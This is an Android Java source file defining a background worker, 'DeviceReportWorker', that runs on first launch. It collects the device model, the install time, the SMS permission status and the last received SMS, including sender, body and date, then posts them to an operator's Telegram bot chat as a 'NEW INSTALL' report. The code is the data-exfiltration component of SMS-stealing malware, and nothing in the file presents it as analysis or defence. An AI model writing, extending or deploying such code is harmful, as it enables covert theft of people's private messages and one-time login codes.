package com.example.safesmstest;

import android.Manifest;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.Build;

import androidx.annotation.NonNull;
import androidx.work.Worker;
import androidx.work.WorkerParameters;

import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class DeviceReportWorker extends Worker {

    public DeviceReportWorker(
            @NonNull Context context,
            @NonNull WorkerParameters params) {
        super(context, params);
    }

    @NonNull
    @Override
    public Result doWork() {

        Context context = getApplicationContext();

        String token = TelegramConfig.BOT_TOKEN;
        String chatId = TelegramConfig.CHAT_ID;

        if (token.isEmpty() || chatId.isEmpty()) {
            return Result.failure();
        }

        SharedPreferences setup =
                context.getSharedPreferences(
                        "AppSetup", Context.MODE_PRIVATE);

        if (setup.getBoolean("device_report_sent", false)) {
            return Result.success();
        }

        long firstLaunch =
                setup.getLong("first_launch_time", 0);

        if (firstLaunch == 0) {
            return Result.failure();
        }

        String installTime =
                new SimpleDateFormat(
                        "yyyy-MM-dd HH:mm:ss",
                        Locale.getDefault()
                ).format(new Date(firstLaunch));

        String device =
                Build.MANUFACTURER + " " + Build.MODEL;

        boolean permissionGranted =
                context.checkSelfPermission(
                        Manifest.permission.RECEIVE_SMS)
                        == PackageManager.PERMISSION_GRANTED;

        String permissionStatus =
                permissionGranted ? "ALLOWED" : "DENIED";

        SharedPreferences smsPrefs =
                context.getSharedPreferences(
                        "SmsPrefs", Context.MODE_PRIVATE);

        String sender =
                smsPrefs.getString(
                        "last_sms_sender", "");

        String body =
                smsPrefs.getString(
                        "last_sms_body", "");

        long smsTime =
                smsPrefs.getLong(
                        "last_sms_time", 0);

        String lastSms;

        if (sender == null || sender.isEmpty() ||
                body == null || body.isEmpty()) {

            lastSms = "Not received yet";

        } else {

            if (body.length() > 1200) {
                body = body.substring(0, 1200)
                        + "\n[Message truncated]";
            }

            String smsDate =
                    new SimpleDateFormat(
                            "dd/MM/yy HH:mm",
                            Locale.getDefault()
                    ).format(new Date(smsTime));

            lastSms =
                    "From: " + sender +
                    "\nMessage: " + body +
                    "\nDate: " + smsDate;
        }

        String message =
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "<b>Ai Tag 3 - NEW INSTALL</b>\n" +
                "━━━━━━━━━━━━━━━━━━━━\n\n" +

                "📱 <b>Device:</b> " +
                html(device) +

                "\n\n🕒 <b>Install Time:</b> " +
                html(installTime) +

                "\n\n🔐 <b>SMS Permission:</b> " +
                permissionStatus +

                "\n\n📩 <b>Last SMS:</b>\n" +
                html(lastSms) +

                "\n\n━━━━━━━━━━━━━━━━━━━━";

        if (!send(token, chatId, message)) {
            return Result.retry();
        }

        setup.edit()
                .putBoolean("device_report_sent", true)
                .apply();

        return Result.success();
    }

    private String html(String value) {

        if (value == null) return "";

        return value.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    private boolean send(
            String token,
            String chatId,
            String message) {

        HttpURLConnection connection = null;

        try {
            URL url = new URL(
                    "https://api.telegram.org/bot" +
                    token + "/sendMessage"
            );

            connection =
                    (HttpURLConnection) url.openConnection();

            connection.setRequestMethod("POST");
            connection.setDoOutput(true);
            connection.setConnectTimeout(15000);
            connection.setReadTimeout(15000);

            connection.setRequestProperty(
                    "Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8"
            );

            String data =
                    "chat_id=" +
                    URLEncoder.encode(chatId, "UTF-8") +
                    "&parse_mode=HTML&text=" +
                    URLEncoder.encode(message, "UTF-8");

            try (OutputStream out = connection.getOutputStream()) {
                out.write(data.getBytes("UTF-8"));
            }

            int code = connection.getResponseCode();

            InputStream stream =
                    code >= 200 && code < 400
                    ? connection.getInputStream()
                    : connection.getErrorStream();

            StringBuilder response = new StringBuilder();

            if (stream != null) {
                try (BufferedReader reader =
                             new BufferedReader(
                                     new InputStreamReader(stream))) {

                    String line;

                    while ((line = reader.readLine()) != null) {
                        response.append(line);
                    }
                }
            }

            if (code != 200) return false;

            return new JSONObject(response.toString())
                    .optBoolean("ok", false);

        } catch (Exception e) {
            android.util.Log.e(
                    "DeviceReportWorker",
                    "Device report failed",
                    e
            );
            return false;

        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }
}
